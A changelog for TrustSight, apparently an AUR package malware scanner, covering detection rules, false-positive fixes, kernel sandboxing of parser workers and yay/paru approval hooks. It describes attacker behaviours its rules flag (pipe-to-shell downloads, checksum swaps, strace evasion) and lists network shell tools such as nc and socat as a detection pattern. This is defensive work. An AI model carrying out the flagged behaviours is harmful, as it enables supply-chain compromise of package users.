- **The AUR watcher runs inside a container again.** The store worker sets private mount propagation with `mount_setattr`, pins `HOME` to its private root and allows 60 seconds for a large store write. The container recipe now documents the AppArmor relaxation that must accompany `seccomp=unconfined`.
- **A full corpus cycle no longer races its own store worker.** The corpus builder keeps `analyze_package_text` outside the parent write transaction and writes the snapshot and profile after analysis. This removes the `database is locked` failure on large cycles.
- **Queued watch work continues without the live interval.** A partial cycle or a failed cycle with resume work pauses briefly (a short capped backoff for failures) instead of waiting for the next `--interval` tick.
- **The gate prompt and output are terminal-safe.** The yay/paru gate prompts on a real terminal, trims and colours the report, and ignores commands inside printed text; the remaining printed-text and partial-array false positives are closed.
- **H046 names the moved dependency and its new owner.** The finding and alert entry identify which adopted dependency exposed the dependent package, rather than naming only the dependent.
- **Runtime-surface rules are tightened.** H009 through H013 avoid the false positives found in the 0.28.0 review while keeping the real runtime signals.

## [0.28.0] - 2026-11-11

### Added

- **`trustsight hook paru` and `trustsight hook yay` set up the approval hooks.** One idempotent command writes the `PreBuildCommand` into `paru.conf` or the `AURPreInstall` handler into yay's `init.lua`, with `--print`, `--dry-run`, `--force` (timestamped backup) and `--remove`. Comments and other keys are preserved; a foreign yay `init.lua` is refused rather than edited, symlinks and non-regular targets are refused, and explicit paths outside the operator's config/home need `--force`. The hook snippets now ship inside the wheel under `trustsight/hooks/`.
- **A dispositioned coverage ratchet for the calibration ledger.** The coverage ledger now records `benign_sources`, `benign_strata`, `benign_state`, `expected_met` and a reviewed `disposition` per rule, so a rule measured only by malicious fixtures is no longer indistinguishable from one exercised by a benign source. `tests/fixtures/coverage-dispositions.json` carries the current deferred gaps, and `scripts/calibration_gates.py --coverage-only` fails when an expected rule appears without a disposition or a deferred `add_*` plan becomes stale. `coverage_ledger.py --check` rebuilds and compares the committed ledger; `--check-existing` does the same against an already-built ledger. The calibration workflow now runs both checks against the freshly built ledger, so a corpus or disposition change cannot leave the committed file silently behind.
- **C001 is corroborated by a signed upstream hash.** A checksum change the current source cannot explain (C001) is reported at INFO and weight 0 when a signed `upstream_hash` entry names the exact `url|version|sha256` triple; an uncorroborated swap keeps its HIGH weight. The entry travels the same signed federation channel as `upstream_repo` and is never fetched. C001 is recorded as a `conditional` anergy entry, so the weekly calibration reviews the downgrade instead of muting the rule.
- **`trustsight preinstall` scans remote packages before install.** A read-only scanner for packages that are not installed yet: it is `inspect --allow-uninstalled` without the flag, analyses the whole recipe for a fresh package and the pending diff for an installed one, and never installs, builds, prompts, or encodes a verdict in its exit status (0 when the scan completed, 2 when it could not). Same report body and renderers as `inspect`. `trustsight-gate` remains the interactive yay/paru approval step.
- **`[deep]` analysis mode is live, and the L9 lane takes an explicit manifest.** `trustsight inspect` now analyses the full AUR dependency closure in deep mode and, for a package whose static score reaches `[deep].threshold`, requests the optional L9 lane when `[verify].enabled` is set. TrustSight does not build packages: the L9 lane inspects an artifact manifest an external build produced, supplied with the new `trustsight verify-build --manifest PATH`. With no manifest the lane reports `l9_unavailable`; its result is reported separately and never changes the static score. `--deep`/`--no-deep` override the config for one run.
- **Static runtime-surface rules H009-H013 (report-only).** The reserved `runtime` ids now analyse the surface a package runs at runtime without executing anything: H009 a network client in a systemd unit's `Exec*` line, H010 a write to a sensitive runtime path from a unit, H011 a privilege-escalating binary in a unit, H012 `TracerPid`/`ptrace`/`strace` detection in a committed runtime carrier, and H013 strace log truncation. They ship anergic (weight 0); the weekly anergic calibration issue drives the eventual weight. The "nothing is executed" invariant is unchanged.
- **T008-T012 report full-AUR history and cycle context.** {#full-aur-history-campaigns} T008 reports a payload appearing after an earlier maintainer transition, T009 a high-value dormant takeover, T010 dependencies redirected to newly added or adopted targets, T011 package reappearance after removal, and T012 an integrity/provenance erosion sequence followed by a payload. All five are INFO, weight 0 and anergic pending the full-AUR benign replay; none performs new network fetches or changes a score.
- **The watcher publishes a signed all-scan stream.** `full-aur --watch` now emits feed-only `trustsight.scans` documents beside the alert stream. Each cycle carries a compact per-package record (status, score, risk, versions, maintainer, rule ids and coverage gaps) and a workload summary (`attempted`, `succeeded`, `fetch_failed`, `not_vetted`, `vanished`, `reserved`, `with_diff`, `alerts`). The documents reuse the Ed25519 feed signature and durable outbox, never go to ntfy, and carry no diff or finding prose. `trustsight full-aur export-scans --output FILE` backfills the same shape from `analysis_history`, grouped into UTC-day synthetic cycles. The feed dashboard uses this as its all-scan denominator; existing alert documents remain the detailed-evidence channel.
- **`trustsight-gate` adds a per-package approval step to yay and paru.** The gate runs `trustsight inspect --allow-uninstalled --depth 1` for every target in the package manager's pre-build hook, prints the report, and asks for a yes/no per package. It is a hard gate: a refusal, an analysis failure, or an unavailable terminal aborts the whole transaction, because neither manager can drop one package at that stage and an AUR package may be a pulled dependency. Includes yay `AURPreInstall` and paru `PreBuildCommand` examples, an explicit `TRUSTSIGHT_GATE_DISABLE=1` bypass, and stable exit codes.
- **The isolated-account and container boundary is documented and exercised.** [Reducing Blast Radius](workflows/reducing-blast-radius.md) describes running the CLI under a dedicated unprivileged account or a read-only container, with explicit `XDG` paths, post-update `status`/`db check` and rule-sync steps, and the Docker seccomp detail the parser workers need. CI now runs the account recipe inside the disposable Arch container, including a simulated package reinstall, and exercises the documented read-only container twice against persistent volumes.

### Changed

- **The in-tree packaging is now `trustsight-dev`.** `packaging/dev` builds the checkout as a package that installs beside `trustsight` under `/opt/trustsight-dev`, adds `trustsight-dev` and `trustsight-gate-dev` wrappers with their config, database and cache under `~/.local/share/trustsight-dev/home`, warns in `prepare()` and in the install script, and makes the dev commands print a `-dev` version suffix. The release package, its version and its contract are unchanged.

### Fixed

- **The yay/paru gate can prompt again, and its report is compact.** Opening `/dev/tty` in `r+` mode builds a seekable buffered stream, which fails on a terminal character device before the prompt is written, so every hook run reported "no terminal for approval" and aborted. The gate now opens the write and read sides separately; a pty regression covers it. The prompt also one-lines a long verdict, hides INFO findings, names the `config sync-rules --update` step when the ruleset is stale, and colours the risk, severity and coverage line when stderr is a terminal.
- **The 2026-11-08/09 false-positive batch, with true-positive twins.** Eight rule families were narrowed to the benign shapes the watcher surfaced without losing the malicious one. H058 treats metadata-only edits (pkgdesc, SPDX license normalisation, comments) as routine maintenance, collapses format-variant families (eot/otf/ttf/woff/woff2), requires an absolute `min_surge` batch floor so a z-test over a small zero-variance baseline cannot read housekeeping as a surge, and aligns the recorded baseline with the sampled statuses. H108/H017 ignore a service command inside printed notice text but keep a real or shell-wrapped `systemctl enable`. H071 rejects a clearnet inner `.i2p` label while keeping a real `.onion`/`.i2p` host. X002 resolves `command -v` lookups and makepkg identity variables. X033 credits files inside a VCS checkout. C001 demotes a checksum refreshed for a committed local source to C002 while a remote artifact rotation stays HIGH. H067 ignores a bare CI guard unless it carries a payload, exit or return. H065 ignores inline interpreter programs such as `node -p`. Regression cases and their positive twins are in `tests/regressions/test_fp_triage_2026_11_09.py`.
- **The T-series temporal rules are wired again.** The shared-pipeline refactor dropped the calls to T001/T002/T003 and T006/T007, so the watcher emitted none of them even though every rule remained registered and unit-tested. The shared scan now emits the change-backed novelty and rotation rules, and the git path emits the metadata/git divergence and packager-history rules. A pipeline regression pins T001/T002/T003 in the resulting report.
- **The gate report is inert and local paru builds still work.** The yay/paru approval gate now sanitizes every value it prints, so package-controlled finding text cannot repaint the terminal or forge a prompt. When paru runs `PreBuildCommand` for a PKGBUILD repository or `-B` local build, a package absent from the AUR falls back to `trustsight lint` on the checked-out recipe instead of aborting the build, including when a version notice is the last stderr line and the AUR miss is the JSON body on stdout. Both paths have live-style regression tests.

- **`Resolved commands` now contains commands only.** The inspect panel and the report carried every resolved added line under that heading, so a full recipe showed `pkgbase`, comments and function braces as commands. The resolved text is split with the same command-position definition the rule families use, and non-command text is reported separately as `resolved_recipe`. The report field is additive; existing consumers of `resolved_commands` now receive only executable lines.
- **T008-T012 read the streams they were shipped with.** T010 matched `depends_added`-style keys that the dependency extractor never produces, so it stayed silent; it now reads the real `depends`, `makedepends` and `checkdepends` fields. T009's `min_dependents` floor read a dependency graph the cycle sweep never built; the sweep now builds the graph once and shares it with the graph rules. When a snapshot is refused and the cgit fallback exceeds the response cap too, the refusal is retained as `snapshot_refused` instead of escaping as a generic fetch failure. The history-replay fixtures use production-shaped dependency detail.

- **The runtime-surface write predicate matches a command, not a substring.** H010 read any `tee` substring as the command, so `/usr/bin/steep` or a `--committee` path under a sensitive prefix was a write. It now matches `tee` as a shell word, and the same bounded scan keeps the regex audit budget.
- **CLI errors cannot inject terminal escapes.** `preinstall` and `inspect` echo a package name back on the not-found and analysis-failure paths; control characters in that name are now stripped at the terminal boundary, and the JSON error carries the cleaned name too. The gate already sanitised its own output.
- **The 2026-11-07 watcher false-positive batch, with true-positive twins.** H058 no longer counts newly added packages as maintainer baseline activity. H059 folds separators before matching package names to repository tokens. H049 treats a pure source-host addition as an expansion, not an origin move. SOURCE_BUCKET knows the project-owned release hosts that were classified unknown. Benign and true-positive regression cases cover each shape.
- **Nested committed companions are scanned.** A companion under `scripts/` or another subdirectory was invisible to the top-level walk, so a helper executed by the recipe could hide one directory down. The walk now recurses, keeps relative paths bounded and traversal-free, and resolves nested blobs by path. A nested helper regression and the hostile path rejection cases remain.
- **Calibrated thresholds reach existing installs.** `thresholds.toml` is written once, so an existing install never saw the newly calibrated E sections. Missing shipped keys are now merged under the user's table, user values still win, and a permissive value can still disable a rule. E001, E002 and E003 are set from the benign corpus at a 0.5% per-rule tail.
- **H046 alerts name the adopted dependency.** An H046 entry named the dependent package but not which adopted dependency exposed it. The finding's dependency now travels onto the alert entry, so the reader can act on the adoption rather than an unrelated downstream name.
- **The packaged CLI survives a typer roll and keeps its option help.** Typer 0.29 imports pydantic when it coerces its first typed parameter, so pydantic is now a declared dependency and a PKGBUILD dependency. Rich also consumed the bracketed `[verify]` and `[deep]` section names in help text; the help now names the config keys `verify.enabled` and `deep`.
- **Two state-key defects and the persisted lifecycles are fixed.** Channel pulls compared only the tag, so the same tag on a different channel read as already pulled; pulls now compare channel and tag, and IOC pulls are keyed per feed. The `line_lex` fast path also skipped a line ending in `$(` and reported no open quote. Alert outbox, campaign, orphan and channel pull state now use frozen state types with pure transitions, and SQLite enforces nonnegative attempts, 0/1 sink flags and a terminal parked state.
### Security

- **The git worker is kernel-confined, and the fetch role no longer speaks TLS or chooses request bytes.** A16 previously acknowledged that a libgit2 memory-safety defect would execute as the operator's own user with the operator's filesystem and network. The worker now enters a user, network and mount namespace with a minimal pivoted root, read-only trusted binds, Landlock ABI 6 scoped signals/abstract sockets, a seccomp allowlist and no capabilities; host paths do not exist in that namespace, so metadata syscalls Landlock cannot mediate cannot reach them. The `read` role has no socket syscalls. The `fetch` role speaks plain HTTP to a parent reverse proxy that accepts only two Git smart-HTTP endpoints for the one package, parses the AUR refs advertisement, synthesises the upload-pack request itself (ignoring the worker body), owns TLS to `aur.archlinux.org`, and stops reading from the worker once the request is forwarded; during refs and pack parsing there is no forwardable outbound path. Freshness and HEAD verification moved to parent-owned `sandbox/fetch_state`: symlink-safe state reads, `verified` and OID validation, atomic 0600 writes, advertised-HEAD comparison through a fresh read worker, `upstream_mtime` freshness, forced-fetch refusal, parent-proxy byte accounting, a kernel-accounted disk/inode watchdog, and offline refusal when no verified state exists. A lost kernel protection refuses the worker, so the package is reported as not vetted rather than analysed with weaker confinement. The OS sandbox requires Landlock ABI 6 (Linux 6.12+); the worker refuses elsewhere.
- **Analysis database access runs through a store worker.** `sandbox/store_worker.py` owns the SQLite connection for the analysis path: reads run read-only, writes are an explicit closed operation set, schema initialization happens in the worker, and the worker enters a writable store role with no network or exec path. The client bounds each request, refuses private/unknown operations, kills a wedged worker, and resets inherited state after `fork`. The parent no longer opens the analysis database for the pipeline or corpus writes.
- **The content worker now owns the analysis tokenizer and snapshot archives.** `trustsight.tokenizer` sends engine operations to `sandbox/manifest_worker.py` instead of spawning a nested tokenizer child, and `full_aur/fetch.py` sends the snapshot tarball bytes there for bounded extraction. `analysis/archive_snapshot.py` is the pure parser: member count, per-member size and total declared bytes are checked before reading, a read-bound refusal becomes `snapshot_refused`, and a malformed archive falls back to the text endpoint. The worker applies `RLIMIT_AS`/`RLIMIT_CPU`/`RLIMIT_FSIZE`/`PR_SET_NO_NEW_PRIVS` before serving; a worker that cannot apply the floor refuses. The `manifest parsing is sandboxed` gate now also fails if the tokenizer or snapshot path returns to the parent. Hardening: the client kills a worker that times out or returns an invalid frame, the manifest cache is byte-bounded, a snapshot is refused above 16 MiB of worker input, truncated members mark the manifest projection incomplete, and every worker applies address-space/CPU/file-size/fd limits before serving.
- **All Rich rendering moved behind a read-role render sandbox.** Every table, panel, cell and progress bar is now built by `sandbox/render_worker.py` from plain JSON; the parent never imports Rich or constructs a Rich object. The worker applies the same ABI-6 floor as the parser workers and refuses to serve if it cannot, so a defect in Rich cannot reach the database, network or writable filesystem. The new `Rich runs only in the render worker` gate fails the build on a stray Rich import or constructor outside `render/` and `render_worker.py`, and on a worker that imports the CLI, database, fetcher or socket modules. Terminal output remains inert: the `terminal output is inert` gate now exercises the sandbox paths. Hardening: the render worker now applies the same resource-limit floor, refuses output past 8 MiB, receives config-derived caps/policy thresholds in the payload instead of reading config inside the sandbox, and the client kills a worker that times out or returns an invalid frame; both clients reset inherited state after `fork`.
- **Manifest parsing moved into a read-role Linux sandbox.** YAML, XML, JSON/JSONC, TOML and INI manifests are now parsed by `sandbox/manifest_worker.py`; the parent receives a `ManifestDoc` projection and never calls the loaders on package-controlled bytes. The worker requires the ABI-6 kernel floor (user/network namespace, Landlock, seccomp, no capabilities) and refuses to serve if it cannot apply it. A dead or timed-out worker is a named coverage gap, not a clean result. The bounded YAML loader also carries the upstream merge-key fan-out fix and refuses duplicate keys, closing a PyYAML 6.0.3 resource-exhaustion path before any post-load walk. SQLite connections now enable defensive/trusted-schema limits and an authorizer; ATTACH is allowed only for the verified legacy seed import.

- **The git worker is now a kernel-confined sandbox, not only a bounded subprocess.** A16 previously acknowledged that a libgit2 memory-safety defect would execute as the operator's own user with the operator's filesystem and network. The worker now enters a user namespace mapping only that unprivileged uid, a private network namespace, a Landlock ruleset that grants the interpreter/source/cache and nothing else, a seccomp allowlist that kills on any other syscall, and drops all capabilities. The `read` role has no socket syscalls at all; the `fetch` role reaches only `aur.archlinux.org:443` through a loopback bridge to a parent CONNECT proxy pinned to that authority, using inherited Unix socketpairs so it cannot create a new Unix socket to a host service. A protection the kernel did not grant is a startup refusal, so the package is reported as not vetted rather than analysed with weaker confinement; `RLIMIT_CORE` and the libgit2 settings remain reported degradations. The old boundary's missing network namespace and seccomp filter are closed; the user namespace maps only the operator's unprivileged uid and every capability is dropped. The OS sandbox is Linux-only (the worker refuses elsewhere).
- **Snapshot read refusals fail closed on the corpus path.** An oversized compressed snapshot response or `.install` member now propagates to the existing `snapshot_refused` coverage gap instead of falling back with no bound-specific gap. Two adversarial archive/response regressions pin the behavior, and the `incomplete coverage fails closed` gate exercises the install-member path; 174 focused fetch, watcher, hardening and security-gate tests pass. Detection rules and scoring are unchanged.
- **The validating fetch proxy requires TLS 1.2 or newer.** The parent-owned connection to `aur.archlinux.org` sets its minimum TLS version explicitly instead of accepting the library default.

## [0.27.1] - 2026-11-04

### Fixed

- **Observed identity ledgers record again, and existing databases are backfilled.** The 0.27.0 pipeline merge dropped the T-series signing-key and maintainer-domain writers on both the git and corpus analysis paths; they are restored, along with added-literal recording on the git path. One-shot migrations seed domains from stored package maintainers and signing keys from stored analysis history, using the earliest available timestamp and placing no-history domains outside the 30-day novelty window, so an identity the database has already seen is no longer reported as novel after upgrading. Read-only analyses still write neither ledger.
- **T007 matches the split maintainer identity.** A `Name <mail>` maintainer is split into display name and address, and each part is matched case-insensitively against the corresponding commit identity fields and the message. Name-only maintainers still match an email local part, and a genuinely absent identity remains reportable.
- **`sync-rules --update --json` reports the remaining drift.** `drifted_shipped_rules()` is recomputed after the sync, so JSON consumers see the post-sync state rather than the pre-sync view the wizard needs. `--full` still returns an empty drift list.
- **The 2026-11-04 watcher false-positive batch, with true-positive twins.** H090 treats quoted `echo` and `printf` notices as data unless the printer output is piped to an executor; H067 ignores a debugger name inside a path; H080 reads `||` inside `[[ ... ]]` as a logical operator; H016/C001 treat dependency-array entries read from the complete recipe as data, not network capability; X033 gives a declared archive's extraction directory and the variable that resolves to it provenance; X024 parses full quoted `PATH` words, trusts staged `PATH` and `PYTHONPATH`, allows flags filtered from themselves, and handles derived `*_NEW` passthroughs. The regression batch carries benign and true-positive cases for every change.

## [0.27.0] - 2026-11-03

### Added

- **T004/T005 start the missing-self axis.** T004 reports a partial `validpgpkeys` removal with no replacement; T005 reports a same-host TLS downgrade whose path also changed (the gap H019's exact match misses). Both are MEDIUM after the locked benign corpus adjudicated them; their measured rates are below.
- **C033/C034 report reviewability damage.** C033 reports a diff that deletes a large fraction of the recipe's comment prose; C034 reports committed `.SRCINFO`/PKGBUILD version drift at INFO, feed-tier. C033 is MEDIUM after calibration; C034 is INFO by design. On the locked 8,393-diff benign corpus, T004 and T005 each fire on two diffs and C033 on 64 (0.02%, 0.02%, 0.76%); C034 fires on none. All are below the 30% fire-rate cap, so T004, T005 and C033 are promoted to MEDIUM (weight 15); C034 remains INFO.
- **Anergy is a standing state.** `trustsight.anergy` forces listed rules to weight 0 whatever severity they declare, `trustsight admin anergic` lists them, the coverage ledger carries an `anergic` section, and two process gates refuse a silent promotion.
- **Campaign context is visible.** W013 promotes standing boundary notes for packages inside an active campaign perimeter, and `campaign_hold`/`campaign_state` carry the advisory into the report.
- **The report states its own state.** A deterministic `self_state` block names cold/warm mode, observation counts, channel tags and observation ages, federation/contact availability, campaign state and a sorted blind list.
- **Weight-0 tags have one home.** The `tag_panel` groups contacts, first-seen events, entropy bumps, annotations and techniques; `TAG_CONVERGENCE` is the bounded INFO escalation.
- **Campaign alerts debounce per window.** One alert per `(rule, campaign-cell)` per campaign TTL, with the refractory state in the cycle audit; shared campaign members are rendered once, sorted and de-duplicated.
- **Tender points record review verdicts.** `trustsight verdict` stores a human disposition, and the report header counts unresolved verdicts over the configured window without claiming damage.
- **The immune-inspired design is documented**, including the rejected runtime gain-control mechanism.

### Changed

- **The commit-signing key carries the new contact address.** `scripts/commit_signing_key.asc` is refreshed with `e@emiliano-go.com` as the primary UID; the retired protonmail UID is retained as a secondary identity until 2027-02-03. The fingerprint is unchanged, so `validpgpkeys` and the workflow pin stay as they are.

### Security

- **Release trust anchor is independent of the released tree.** `verify_release.py` requires the pinned signing fingerprint from the default-branch workflow; `publishing.yml` also refuses a target that is not an ancestor of master, and `release-pkgbuild.yml` checks the fingerprint rather than accepting any imported key.
- **Critical-path signing now covers the gate bodies and trust modules.** `scripts/gates/*` and the release, signature, IOC, watchlist, reporting, verdict, coverage, schema and API/CLI render modules need a signed commit and CODEOWNERS review.
- **Expired IOC indicators stay visible.** The match path now queries expired entries too, so an expired-only source produces an `expired=True` match instead of silence.
- **Signed-data bounds tightened.** IOC lines/entries, watchlist release size/entries and seed directory JSONL lines are capped; directory seeds reject symlinks; v2 maintainer rows cannot add a second count under one `name_hash`.
- **Operator inputs are fingerprinted.** URL acknowledgements, patterns, hosts, naming and IOC tables now participate in `config_fingerprint`.
- **Detection and calibration are signed-critical.** `anergy.py` and `anergy.json`, the calibration gate bodies and scripts, the fixture generators and the analysis engines/regressions now share the critical-path policy (prefixes plus exact files), so a rule or gate cannot be weakened by an unsigned commit. A new anergic entry must name its release section and the rule in the changelog; the previous gate checked only promotions.
- **Local state hardened.** Doc-cache files are owner-only and atomically written with `mkstemp`; webhook/feed URLs are redacted from diagnostics; child processes use a fixed trusted `PATH`; existing database files are chmodded `0600`; fallback release tags are validated; federation requires HTTPS outside loopback; seed/watchlist terminal renders are inert.

### Fixed

- **Trusted toolchain paths and large-vendor hosts.** X024 and H025 no longer report a `PATH`/`LD_LIBRARY_PATH` append assembled from a trusted build root or a default-expanded toolchain (`local cuda_root="${CUDAToolkit_ROOT:-${CUDA_PATH:-/opt/cuda}}"`); untrusted variables, command substitutions, runtime prefixes and `LD_PRELOAD` still fire. The exact-host allow-list now carries Anomaly (`anoma.ly`, also retained in `[source_host_divergence]`), Tencent (`qqdl.gtimg.cn`), Microsoft/NuGet (`api.nuget.org`), SUSE/openSUSE (`download.opensuse.org`) and KDE (`invent.kde.org`); Discord was already listed, while Wyrd, Septabee, Izoone, Yarn and `api.ip.sb` remain reported. The locked benign corpus re-measures at a 74.7% zero-rate, a 6.6% flag rate above the 20-point threshold, a 93.4th percentile for 20 and a 29.6% ruleset trigger rate; benign p95 stays 30 against malicious p5 40.
- **The unreleased-surface hardening audit.** Unknown-host documentation sources are charged again (the name is attacker-controlled); X013 reports `pacman-key --populate` unless the package ships and checksums the keyring; T004 reports a decoy replacement, T005 pairs sources by host and catches a fragment-only downgrade; X002 sees a one-line function or case body; H108 ignores unquoted printer prose; C033 counts inline comments; C034 reads `.SRCINFO` from the diff; SOURCE_BUCKET trusts the exact vendor hosts, not the registered domain. The locked benign corpus re-measures at a 74.7% zero-rate and a 29.6% ruleset trigger rate; benign p95 stays 30 against malicious p5 40.
- **One lexical command position, and the detection fixes behind it.** Every rule family now reads `shell_words` for command position, so wrappers, grouping, reserved words and `case` arms agree instead of drifting apart. X002 treats a file-writing launcher heredoc as packaged content even when the diff interleaves an older heredoc around it (tape16-bin), and C007 only matches architecture-keyed `source_<arch>=(...)` arrays, not a `source_version` scalar (pivra). Each correction keeps its malicious positive control.
- **C011 ignores declared documentation sources and exempts one vendor host.** A URL declared as a documentation source (`LICENSE`, `README`, `COPYING`) is not the prebuilt artifact and can no longer supply C011's divergent host (snishaper-bin). Anomaly's `anoma.ly` is added to `[source_host_divergence] allow` as a C011 exemption and also to the exact-host allow-list (`[official_hosts]`) as a large-vendor distribution host, so C011, SOURCE_BUCKET and novelty are quiet for it (hex-bin); the `[source_host_divergence]` entry is retained. Wyrd Company's `repo.wyrd.foo` remains reported: a new, zero-vote vendor host does not meet the official-domain trust bar (wyrwood-bin, toha-bin). The locked benign corpus re-measures at a 74.7% zero-rate and a 29.6% ruleset trigger rate; benign p95 stays 30 against malicious p5 40.

## [0.26.0] - 2026-10-30

### Added

- **H105-H108 cover additional AUR campaign shapes.** New detections cover placeholder-package replacement, foreign package-manager bootstrap, archive/source divergence, and related cross-file delivery behavior, with calibration fixtures and registry history preserved.
- **G011 reports maintainer package-creation bursts.** Correlation now records a bounded cluster when one maintainer creates an unusual package family in a cycle, without changing the score or hiding the underlying evidence.
- **Exhaustive live-rule assurance.** All 273 live rules now have explicit registry-to-emitter wiring checks plus positive and negative behavior coverage, including native stateful and pipeline interfaces. The 11 historical registry anchors remain intentionally non-emitting.
- **A one-off H104 snapshot backfill.** `scripts/backfill_h104.py` scans a watcher database's `pkgbuild_snapshots`, attaches H104 to each package's most recent analysis, and updates the stored fact. It is idempotent and dry-run capable; the incremental watcher never revisits a removed placeholder package.

### Changed

- **Watcher cycles use less memory and CPU.** Repeated recipe, metadata, and analysis work is reduced while cycle state, fail-closed coverage, and alert behavior remain unchanged. Large analysis, configuration, temporal, review, and baseline modules were also separated into cohesive private modules without changing their public interfaces.
- **Published calibration figures are refreshed.** The locked 8,393-diff corpus now measures a 73.4% benign zero-rate, a 6.6% flag rate above the default threshold, and a 30.9% ruleset trigger rate. Benign p95 remains 30 against malicious p5 of 40.

### Fixed

- **CLI exit statuses and configuration errors are reliable.** The console entry point now preserves Typer's intended exit status, sweep subcommands are covered end to end, and malformed `lint-rules` TOML produces a clean configuration error rather than a traceback.
- **Fail-open discovery and baseline-import paths.** Invalid or failed version comparisons now use the deterministic fallback instead of appearing equal, RPC read deadlines follow the bounded retry path, capped archive snapshots report incomplete coverage, and signed baseline metadata is validated before any imported state is committed.
- **The 2026-10-30 watcher false-positive batches, with true-positive twins.** H080 requires indirect expansion in the command word; X002 treats non-shell heredocs as data; H072 does not pair written data artifacts as payloads; H042 abstains on unresolved hidden names and known build-config dotfiles; X005 ignores quoted printer text; R152 ignores comments and inert printed URLs. H001/H003 recognize architecture-keyed and mixed checksum arrays, D002 requires a same-length typo for four-letter names, and C005/C011 recognize curated Debian and Ubuntu mirrors. Every correction retains its malicious positive control.
- **The `pygit2` floor is raised to 1.20.1 (libgit2 1.9.7).** 1.20.0 bundles
  libgit2 1.9.6, which is exposed to the libssh2 remote-path command injection
  (CVE-2026-5917) as well as the older delta result-size allocation flaw. The
  `libgit2 is not the vulnerable version` gate now checks every declared floor
  (`pyproject.toml`, both PKGBUILDs and `.SRCINFO`) as well as the runtime
  version, so a lowered floor cannot reintroduce the affected bundle on a fresh
  install.
- **The 2026-10-28 watcher false-positive batch, with true-positive twins.**
  H082/H016 no longer pair a release-digest lookup (`curl … | jq …` into a
  text utility, never saved) with a later execution; a named output or a pipe
  to a shell still fires. H017 treats an escaped `\$(...)` inside a quoted
  `echo` as printed text. H072 exempts the package's own `$pkgdir` output.
  X002 ignores `case` arm labels such as `0.*|1.*)`. X024 ignores a path read
  from the recipe's own git metadata (`git config`/`ls-tree`/`rev-parse`).
  Four vendor release hosts (`repo.secureblue.dev`, `repo.yandex.ru`,
  `nebula.gg`, `downloads.sejda-cdn.com`) join the official bucket, which
  also stops NOVELTY charging them. NOVELTY leaves an unresolved substitution
  unresolved instead of scoring an empty token. H058 stands down on a batch
  of routine version/checksum bumps, and keeps the finding when any member is
  not routine. The pinned corpus now measures a 73.0% benign zero-rate, a
  6.8% flag rate and a 31.0% ruleset trigger rate; the published figures move
  with it. Regression cases and their positive twins are in
  `tests/regressions/test_fp_triage_2026_10_28.py`.
- **The 2026-10-27 watcher false-positive batch, with true-positive twins.**
  H042 no longer reads a dot-suffixed file written through a command
  substitution (`sed -i … "$(_get_app_dir)/name.desktop"`) as a hidden drop;
  a real leading-dot write outside the build trees still fires. C001 exempts
  a package manager's own registry fetch (`cargo fetch --locked`) and a
  network-client name used as an `install`/test operand (`yt-dlp`, `[ -f
  yt-dlp ]`), while `curl …` and `yt-dlp <url>` in a build function still
  count. H059 resolves bash substring expansion (`${var::1}`) and treats a
  still-unresolved repository URL as unknown rather than divergent. A URL
  inside a `.install` hook is a runtime endpoint, not a declared source, so it
  no longer charges SOURCE_BUCKET/NOVELTY (H106/H035 still see it).
  Project-owned release hosts (`files.grass.io`, `eda.gowinsemi.cn`,
  `git.bnema.dev`, `git.timfalken.com`) join the official bucket. The harness
  URL check strips a `git+`/`hg+` transport prefix before comparing a finding
  with `source=()`. Regression cases and their positive twins are in
  `tests/regressions/test_fp_triage_2026_10_27.py`.
- **Multi-line quotes are reconstructed in context, and quoted data is not a command.** A line that opens inside a `"`/`'`/`$'…'` string continuing from a context or earlier added line is now rebuilt from that state rather than treated as fresh shell input. Command rules skip a line that is entirely quoted data, while `$(…)` and backticks inside double quotes still run. H065 uses the same stateful pass, so a continuation line cannot be reported as obfuscation. The leaf lexer also caps each line at the tokenizer bound and resets quote state past the cap, so an oversized line cannot hide the following recipe behind a late quote or heredoc.
- **The tokenizer resolves more bash forms and fewer false "unresolved" boundaries.** `${v:+alt}` and `${v:?message}` now resolve when `v` is set; `:?` stays unresolved when unset because the shell aborts. `$"..."` is read as the quoted string rather than `$...`, and `${p//\//_}` substitutes on escaped slashes instead of silently returning the value unchanged. Multiple heredocs on one line are tracked in opener order by one shared parser, so the second body is data in both readers; `<<<word` no longer opens a phantom heredoc, and a quoted delimiter with spaces is one opener.
- **The corpus first-seen path now matches the review path.** A first
  analysis still reads H091 checksum parity, the placeholder and name-shadow
  checks, the M-series annotations, and the install scriptlet; previously it
  skipped them because it was a parallel implementation. Dynamic and
  epoch/pkgrel versions now come from the shared full-version reader, the
  corpus records its recipe/dependency index on first sight, dependency
  coverage uses the added-name gap, declared source names are passed to the
  tree scan, and an unread `.install` is a tree gap rather than complete
  coverage. The dependency walk also finishes before the parent's stage
  tracking starts, so a child's failed stage cannot leak into the parent's
  coverage. The synthetic install hunk rejects path names that could forge a
  diff header.

- **The 2026-10-26 watcher false-positive batch, with true-positive twins.**
  X013 accepts a registry assignment that names only the public npm/PyPI
  hosts while a private registry still fires. X024 no longer reads `PATH` as
  the tail of a build-tool variable such as `ELECTRON_OVERRIDE_DIST_PATH`, and
  a PATH prepend built from a local toolchain directory under `$HOME`/`$srcdir`
  is quiet while an undefined variable still fires. X014 keeps `ENV`
  case-sensitive, so Python's `env=` is not the shell startup variable.
  H100 only accepts a path-like `install=` value, and interpreter heredocs are
  data for shell rules (Python's `install =`, `env=` and prose no longer fire
  H100/X014/X033). H042 treats a relative helper file with a directory
  component as inside the build tree; H032 ignores creating `$HOME` itself;
  R058 checks the destination rather than an absolute source copied with
  `-t`; and C001 ignores JavaScript text from a `node -p` version probe.
  Every fix ships with its true-positive twin in
  `tests/regressions/test_fp_triage_2026_10_26.py`.

- **Dependency arrays are no longer truncated at 60 lines.** The span limit is now a soft trigger: when the closing paren is still in the diff the array keeps its later additions, while an array whose closer is absent is still dropped at the file boundary. Post-state validation also folds the recipe's scalars, so `depends=("${_lib}-x")` is compared by its resolved value rather than skipping validation. A long closed array is the reproducer: a dependency added after line 60 was invisible to every D-rule.
- **D005 owns absolute `provides`/`replaces` claims, and D003 covers transfer clients.** H064/D004 still report a claim added in the diff; D005 now reports the same claim when it was already in the recipe, with sonames and variants suppressed. D003's `[patterns] network_tools` list adds `axel`, `lftp`, `ftp`, `tftp`, `socat`, `netcat`/`ncat`/`nc`, `telnet`, `sshpass` and `openssh`; existing `patterns.toml` files are repaired in place only when they still carry the exact old list.

